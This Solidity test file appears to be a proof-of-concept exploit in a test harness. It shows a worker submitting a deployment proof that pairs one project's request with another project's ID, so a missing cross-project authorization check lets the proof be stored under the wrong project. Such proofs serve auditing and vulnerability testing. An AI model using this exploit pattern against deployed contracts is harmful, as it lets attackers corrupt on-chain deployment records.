// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_23_L03_r1 is ExhibitHarness {
    function _setupProjectA(address worker) private returns (bytes32 reqA) {
        vm.prank(worker);
        reqA = blueprint.createProjectIDAndPrivateDeploymentRequest(
            bytes32(uint256(0xA11CE)), "proposalA", worker, "https://a.example"
        );
    }

    function _createProjectB(address creator) private returns (bytes32 projB) {
        vm.prank(creator);
        projB = blueprint.createProjectID();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        address worker = address(0xB0B);
        address creator = address(0xCAFE);
        _attacker(worker);

        bytes32 reqA = _setupProjectA(worker);
        bytes32 projB = _createProjectB(creator);

        string memory proof = "cross-project-proof";
        assertEq(blueprint.getDeploymentProof(reqA), "", "proof already set");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("submitProofOfDeployment(bytes32,bytes32,string)")),
            projB,
            reqA,
            proof
        );

        vm.prank(worker);
        bool ok = _bypass("crossProjectProofAssociation", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(blueprint.getDeploymentProof(reqA), proof, "proof not stored under mismatched project");
    }
}
